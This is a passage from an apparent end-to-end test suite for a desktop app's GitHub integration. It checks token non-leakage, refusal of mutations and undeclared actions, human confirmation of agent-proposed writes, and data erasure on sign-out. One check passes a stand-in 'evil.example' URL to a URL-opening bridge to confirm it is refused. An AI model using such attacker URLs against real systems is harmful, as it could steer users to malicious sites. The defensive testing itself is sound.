  assert.ok(consentCheck.bodyOverflowY <= 2, `Consent modal must fit desktop viewport without clipping/scroll, got overflowY=${consentCheck.bodyOverflowY}`)
  assert.equal(consentCheck.footnoteFullyVisible, true, 'Scopes footnote must be fully visible and never clipped at bottom')
  await page.screenshot({ path: join(report, 'github-consent-modal-light.png') })

  await page.evaluate(() => document.getElementById('layout')?.classList.add('dark'))
  await page.waitForTimeout(220)
  await page.screenshot({ path: join(report, 'github-consent-modal-dark.png') })
  await page.evaluate(() => document.getElementById('layout')?.classList.remove('dark'))
  await page.waitForTimeout(220)

  const origViewport = page.viewportSize()
  await page.setViewportSize({ width: 390, height: 844 })
  await page.waitForTimeout(100)
  const narrowConsent = await page.evaluate(() => {
    const body = document.querySelector('#modal #body')
    const facts = [...document.querySelectorAll('#modal .spConsentFact')].map(el => el.getBoundingClientRect())
    return {
      overflowX: body.scrollWidth - body.clientWidth,
      singleColFacts: facts.length === 4 && facts[1].top >= facts[0].bottom - 1
    }
  })
  assert.ok(narrowConsent.overflowX <= 1, `Narrow consent modal must have zero horizontal overflow, got ${narrowConsent.overflowX}`)
  assert.equal(narrowConsent.singleColFacts, true, 'Connection target facts must stack into 1 column at 390px')
  await page.screenshot({ path: join(report, 'github-consent-modal-narrow.png') })
  if (origViewport) await page.setViewportSize(origViewport)

  await modal.locator('#confirmAccountConsent').click()
  await modal.waitFor({ state: 'hidden' })
  await ghRow.locator('.spPill.ok', { hasText: '已授权' }).waitFor({ timeout: 10000 })
  assert.equal(existsSync(ticket), false, 'Re-confirming already signed-in GitHub account must not launch OS browser')

  await page.keyboard.press('Escape')
  await page.locator('#settingsPage').waitFor({ state: 'hidden' })

  // Counter 1 (= 0): Tokens NEVER appear in UI account summary or any file under devHome!
  const acctList = await uiApi('accounts')
  assert.equal(acctList.status, 200)
  assert.equal(acctList.text.includes('ghu_e2e_secret'), false, 'Counter 1: access token leaked to UI API')
  assert.equal(acctList.text.includes('ghr_e2e_secret'), false, 'Counter 1: refresh token leaked to UI API')
  const ghGroup = acctList.json.groups.find(g => g.issuer === 'https://github.com' && g.signedIn)
  assert.ok(ghGroup, 'Signed-in GitHub account group must exist')

  // Open ai.longe.github via GET /api/open/{key} to get a valid page session token & generation
  const opened = await uiApi(`open/${encodeURIComponent(ghKey)}`)
  assert.equal(opened.status, 200, `open failed: ${opened.text}`)
  const { generation, token: pageToken } = opened.json

  // 3. Read-only GraphQL allowed + ETag 304 saved + GraphQL mutation REFUSED (Counter 2 = 0)
  const gqlOk = await uiApi('network/request', {
    key: ghKey, generation, token: pageToken, destination: 'github-api',
    path: '/graphql', method: 'POST', account: 'github',
    queryId: 'inbox-review-requested', variables: { q: 'is:open', first: 10 }
  })
  assert.equal(gqlOk.status, 200, `GraphQL query failed: ${gqlOk.text}`)
  assert.ok(gqlOk.json.body.includes('[M19] E2E PR'))

  const gqlMut = await uiApi('network/request', {
    key: ghKey, generation, token: pageToken, destination: 'github-api',
    path: '/graphql', method: 'POST', account: 'github',
    body: JSON.stringify({ query: 'mutation { addComment(input:{}) { clientMutationId } }' })
  })
  assert.notEqual(gqlMut.status, 200)
  assert.equal(mock.counters.graphqlMutationReceived, 0, 'Counter 2: GraphQL mutation reached server')

  const pr1 = await uiApi('network/request', {
    key: ghKey, generation, token: pageToken, destination: 'github-api',
    path: '/repos/xnoetic/longe/pulls/433', method: 'GET', account: 'github'
  })
  assert.equal(pr1.status, 200)
  assert.equal(pr1.json.headers.etag, '"e2e-pr-433-v1"')
  const pr2 = await uiApi('network/request', {
    key: ghKey, generation, token: pageToken, destination: 'github-api',
    path: '/repos/xnoetic/longe/pulls/433', method: 'GET', account: 'github',
    ifNoneMatch: '"e2e-pr-433-v1"'
  })
  assert.equal(pr2.status, 200)
  assert.equal(pr2.json.status, 304)
  assert.equal(mock.counters.etag304Served, 1)

  // 4. Closed action channel: Tier 1 comment succeeds; Agent propose requires confirmation (Counter 3 = 0);
  //    undeclared mergePullRequest refused (Counter 4 = 0)!
  const tier1 = await uiApi('github/action/execute', {
    key: ghKey, generation, token: pageToken, action: 'comment',
    input: { owner: 'xnoetic', repo: 'longe', number: 433, body: 'E2E Tier-1 comment' }
  })
  assert.equal(tier1.status, 200)
  assert.equal(tier1.json.phase, 'settled')
  assert.equal(mock.counters.writeRequests, 1)

  const undecl = await uiApi('github/action/execute', {
    key: ghKey, generation, token: pageToken, action: 'mergePullRequest',
    input: { owner: 'xnoetic', repo: 'longe', number: 433 }
  })
  assert.equal(undecl.status, 400)
  assert.equal(undecl.json?.code, 'GITHUB_ACTION_UNDECLARED')
  assert.equal(mock.counters.writeRequests, 1, 'Counter 4: undeclared action executed')

  const prop = await uiApi('github/action/propose', {
    action: 'comment',
    input: { owner: 'xnoetic', repo: 'longe', number: 433, body: 'Agent proposed comment' },
    sourceLabel: 'E2E 工作台'
  })
  assert.equal(prop.status, 200)
  assert.equal(mock.counters.writeRequests, 1, 'Counter 3: Agent proposal wrote before Host confirmation')

  const conf = await uiApi('github/action/confirm', {
    ticketId: prop.json.ticketId, expectedDigest: prop.json.digest
  })
  assert.equal(conf.status, 200, `confirm failed: ${conf.text}`)
  assert.equal(conf.json.phase, 'settled')
  assert.equal(mock.counters.writeRequests, 2)

  // 5. Workbench material watermark gate: public allowed <= 64 KiB; private REFUSED with WATERMARK_EXCEEDED (Counter 5 = 0)
  const pubMat = await uiApi('github/material/prepare', {
    pointer: 'longe://github/xnoetic/longe/pull/433',
    pageClaimedSensitivity: 'public',
    modelMaxSensitivity: 'public'
  })
  assert.equal(pubMat.status, 200)
  assert.ok(pubMat.json.fencedPayload.startsWith('<referenced_objects authoritative="false">'))
  assert.ok(pubMat.json.payloadBytes <= 65536)

  const privMat = await uiApi('github/material/prepare', {
    pointer: 'longe://github/xnoetic/private-notes/pull/7',
    pageClaimedSensitivity: 'public',
    modelMaxSensitivity: 'public'
  })
  assert.equal(privMat.status, 403)
  assert.equal(privMat.json.code, 'WATERMARK_EXCEEDED')
  assert.equal(mock.counters.privatePullFetched, 0, 'Counter 5: private PR content fetched despite watermark refusal')

  // 6. Open real bundled GitHub app in desk, verify 0-installation onboarding card with clickable trusted URL,
  //    then save a draft through real zero-network Longe.GitHub.Worker, sign out and verify partition is erased (Counter 7 = 0)
  mock.control.zeroInstallations = true
  await page.locator('#deskband .deskTile').filter({ hasText: 'GitHub' }).locator('.deskOpen').click()
  const ghFrame = page.frameLocator('#surface .appPane[data-slot="main"]:not([hidden]) iframe')
  await ghFrame.locator('#accountBadge.active').waitFor({ timeout: 20000 })
  await press(page, ghFrame.locator('#refreshBtn'))

  // 0-installation onboarding card shows @login, visible official install URL, hides redundant empty box,
  // and its primary CTA opens https://github.com/apps/xnoetic-longe/installations/new via Host OS browser launcher.
  await ghFrame.locator('#zeroInstallBanner:not([hidden])').waitFor({ timeout: 20000 })
  assert.match(await ghFrame.locator('#zeroInstallTitle').textContent(), /@e2e-octocat/)
  assert.equal(
    (await ghFrame.locator('#zeroInstallUrl').textContent()).trim(),
    'https://github.com/apps/xnoetic-longe/installations/new'
  )
  assert.equal(await ghFrame.locator('#inboxEmpty').isVisible(), false, 'Redundant empty box must stay hidden when zero-install card is shown')
  await press(page, ghFrame.locator('#openInstallUrlBtn'))
  for (let i = 0; i < 40 && !existsSync(ticket); i++) await new Promise(r => setTimeout(r, 100))
  assert.equal(existsSync(ticket), true, 'Clicking install CTA must launch OS browser')
  const launchedInstallUrl = readFileSync(ticket, 'utf8')
  unlinkSync(ticket)
  assert.equal(launchedInstallUrl, 'https://github.com/apps/xnoetic-longe/installations/new')

  // Non-GitHub URLs are refused by githubOpenUrl bridge with zero browser launch.
  const ghPage = await (await page.locator('#surface .appPane[data-slot="main"]:not([hidden]) iframe').elementHandle()).contentFrame()
  const evilOpen = await ghPage.evaluate(async () => {
    try { await window.Longe.githubOpenUrl('https://evil.example/install'); return 'allowed' }
    catch (err) { return err?.code || 'rejected' }
  })
  assert.notEqual(evilOpen, 'allowed', 'Non-GitHub URL must be refused by githubOpenUrl')
  assert.equal(existsSync(ticket), false, 'Refused URL must never launch OS browser')

  // Once user authorizes repositories and clicks "我已授权，立即刷新", onboarding card disappears and inbox loads.
  mock.control.zeroInstallations = false
  await press(page, ghFrame.locator('#refreshAfterInstallBtn'))
  await ghFrame.locator('#zeroInstallBanner').waitFor({ state: 'hidden', timeout: 20000 })
  await ghFrame.locator('#inboxList .ghListItem').first().waitFor({ timeout: 20000 })

  // Workbench R-77. The shell's pointer opens that very item in the page it came with.
  await ghFrame.locator('#navActivity').click()
  const jumped = await ghPage.evaluate(() => window.Longe.openReference('longe://github/xnoetic/longe/pull/433'))
  assert.equal(jumped?.ok, true, `Pointer did not open: ${JSON.stringify(jumped)}`)
  await ghFrame.locator('#reviewShell:not([hidden])').waitFor()

  // R-114. A review goes out only after the whole text was shown by Longe itself; Escape sends nothing.
  const writesBefore = mock.counters.writeRequests
  await ghFrame.locator('#revDraftInput').fill('E2E 评审意见全文')
  await ghFrame.locator('#reviewRequestChangesBtn').click()
  const confirmBox = page.locator('dialog[open]')
  await confirmBox.waitFor()
  assert.match(await confirmBox.innerText(), /E2E 评审意见全文/)
  await page.screenshot({ path: join(report, 'github-host-confirm.png') })
  await page.keyboard.press('Escape')
  await confirmBox.waitFor({ state: 'hidden' })
  await new Promise(r => setTimeout(r, 1500))
  assert.equal(mock.counters.writeRequests, writesBefore, 'Cancelling the confirmation must not write')

  const partitionsDir = join(devHome, 'bundled-ai.longe.github-v1', 'private', 'partitions')
  assert.ok(existsSync(partitionsDir) && readdirSync(partitionsDir).length >= 1, 'Worker must persist inbox under opaque partition')

  const signOutRes = await uiApi('accounts/sign-out', {
    issuer: ghGroup.issuer,
    clientId: ghGroup.clientId
  })
  assert.equal(signOutRes.status, 200, `sign-out failed: ${signOutRes.text}`)

  // Host R-83, R-115. Another window signed out. The open page is told, and keeps nothing of that account.
  await page.evaluate(() => {
    const other = new BroadcastChannel('longe:app-changes')
    other.postMessage('accounts')
    other.close()
  })
  await ghFrame.locator('#signedOutGate:not([hidden])').waitFor({ timeout: 10000 })
  assert.equal(await ghFrame.locator('#inboxList .ghListItem').count(), 0, 'The inbox of a signed-out account must leave the page')
  assert.equal(await ghFrame.locator('#revDraftInput').inputValue(), '', 'The draft of a signed-out account must leave the page')

  const remainingPartitions = existsSync(partitionsDir) ? readdirSync(partitionsDir) : []
  assert.equal(remainingPartitions.length, 0, 'Counter 7: GitHub account partition must be physically erased after sign-out')

  // Scan devHome files to confirm ZERO plaintext ghu_/ghr_ tokens leaked on disk (Counter 1 = 0)
  let diskTokenHits = 0
  function scanDir(p) {
    for (const entry of readdirSync(p, { withFileTypes: true })) {
      const full = join(p, entry.name)
      if (entry.isDirectory()) scanDir(full)
      else if (entry.isFile()) {
        try {
          const buf = readFileSync(full, 'utf8')
          if (buf.includes('ghu_e2e_secret') || buf.includes('ghr_e2e_secret')) diskTokenHits++
        } catch {}
      }
    }
  }
  scanDir(devHome)
  assert.equal(diskTokenHits, 0, 'Counter 1: plaintext GitHub tokens must never appear on disk')

  // Counter 6 (= 0): zero page errors & zero unintended external browser requests
  assert.deepEqual(pageErrors, [], 'Counter 6: zero page errors')
  assert.deepEqual(outside, [], 'Counter 6: zero unintended external browser requests')
})
